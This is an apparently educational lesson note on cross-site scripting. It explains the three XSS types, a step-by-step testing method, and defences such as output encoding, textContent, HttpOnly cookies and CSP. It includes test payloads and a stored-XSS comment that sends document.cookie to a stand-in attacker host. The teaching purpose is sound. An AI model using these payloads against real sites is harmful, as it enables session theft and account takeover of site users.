# Lesson 2 — Cross-Site Scripting (XSS)

Lesson notes from the cybersecurity learning discussions (priority order), companion to the lab files in `../104-labs/`. Examples are for isolated lab environments only — your own VMs / lab apps, never real systems.

---

**What it is**
The same root idea as SQL Injection, one layer up. There, user data became SQL code in the *database*. Here, user data becomes JavaScript/HTML code in **another user's browser**.

A site takes your input and prints it back into a page without encoding it:
```html
<p>Welcome, <INPUT></p>
```
The browser can't tell which parts the site wrote and which parts the attacker typed — so it runs all of it.

**The 3 types — this is the whole classification**

**1. Reflected XSS** — payload bounces off the server, once
Search page prints your search term back:
```
https://example.com/search?q=<script>alert(1)</script>
```
Final HTML the victim's browser receives:
```html
<p>Results for: <script>alert(1)</script></p>
```
The script runs immediately. But the attacker has to get the victim to click that crafted link — it's not stored anywhere.

**2. Stored XSS** — the dangerous one, payload saved in the database
Attacker posts a comment:
```html
Great post! <script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>
```
That comment is saved. Now **every** visitor to that page gets the attacker's script in their browser, running as if the site itself wrote it — because as far as the browser is concerned, it did. This is how session cookies get stolen and accounts get taken over without passwords. One payload, many victims, no link-clicking needed.

**3. DOM-based XSS** — never touches the server
JavaScript on the page itself takes something from the URL and writes it into the page unsafely:
```javascript
document.getElementById('name').innerHTML = location.hash.slice(1)
```
Visiting `example.com/page#<img src=x onerror=alert(1)>` runs it, purely in the browser. Server logs show nothing — which is why this type is missed most.

**How people do it, step by step**
1. Find a place input is shown back — search box, comment, profile name, error message.
2. Test: type `<b>hello</b>`. If it shows **bold**, your input is being treated as HTML, not text.
3. Escalate from HTML to script: `<script>` is often filtered, so the common test payload is an event handler, which usually isn't:
   ```html
   <img src=x onerror=alert(1)>
   ```
   No valid image → error fires → JavaScript runs.
4. Swap `alert(1)` — just the lab proof-of-concept — for the real payload: steal the session cookie, make requests as the victim, deface the page, redirect to a fake login.

**Impact**
Anything JavaScript in that page can do, the attacker can do *as the victim*: read the page, send requests with the victim's login, change content they see. It does **not** directly attack the server — it attacks everyone who uses the site.

**The fix — output encoding, the XSS version of prepared statements**

Same principle as SQL: **separate code from data, at the point of output.**

When printing user data into HTML, encode it so the browser treats it as *text to display*, never *markup to parse*:
```
Attacker typed:  <script>alert(1)</script>
Encoded output:  &lt;script&gt;alert(1)&lt;/script&gt;
Browser shows:   <script>alert(1)</script>   ← as harmless visible text
```
In practice:
- **Use a framework's automatic escaping** — React, Angular, and template engines like Jinja/Thymeleaf encode by default. XSS usually appears where someone bypassed it on purpose, e.g. React's `dangerouslySetInnerHTML` or writing `.innerHTML` by hand.
- **Never put user data into `.innerHTML`** — use `.textContent`, which can only ever be text.
- **Defence in depth:** `HttpOnly` cookies, so even a successful XSS can't read the session cookie with JavaScript, and a Content Security Policy (CSP) header that refuses inline scripts.

Escaping on *input* is not the fix, for the same reason as SQL: you can't guess every encoding and context. Encode on *output*, in the right context — HTML, attribute, and JavaScript contexts each need different encoding.

Notice the pattern across both labs so far: **injection = data crossing a boundary and being parsed as code.** SQLi was the database boundary, XSS is the browser boundary. #3 IDOR, next, breaks that pattern — no code injection at all.

---

## Memory Map — #2 Cross-Site Scripting (XSS) (tiny)

```
#2 XSS — user data becomes JAVASCRIPT in a victim's browser
  3 types: REFLECTED (in the response at once) ·
           STORED (saved, fires for every viewer) ·
           DOM (client-side JS writes it into the page)
  runs with the VICTIM's session on the real site — site itself serves it
  FIX: OUTPUT ENCODING for the context (framework auto-escaping,
       textContent never innerHTML)
  depth: HttpOnly (JS can't read the cookie) · CSP (limits what runs)
  thread: same as SQLi — data crossed a boundary and got PARSED AS CODE
```
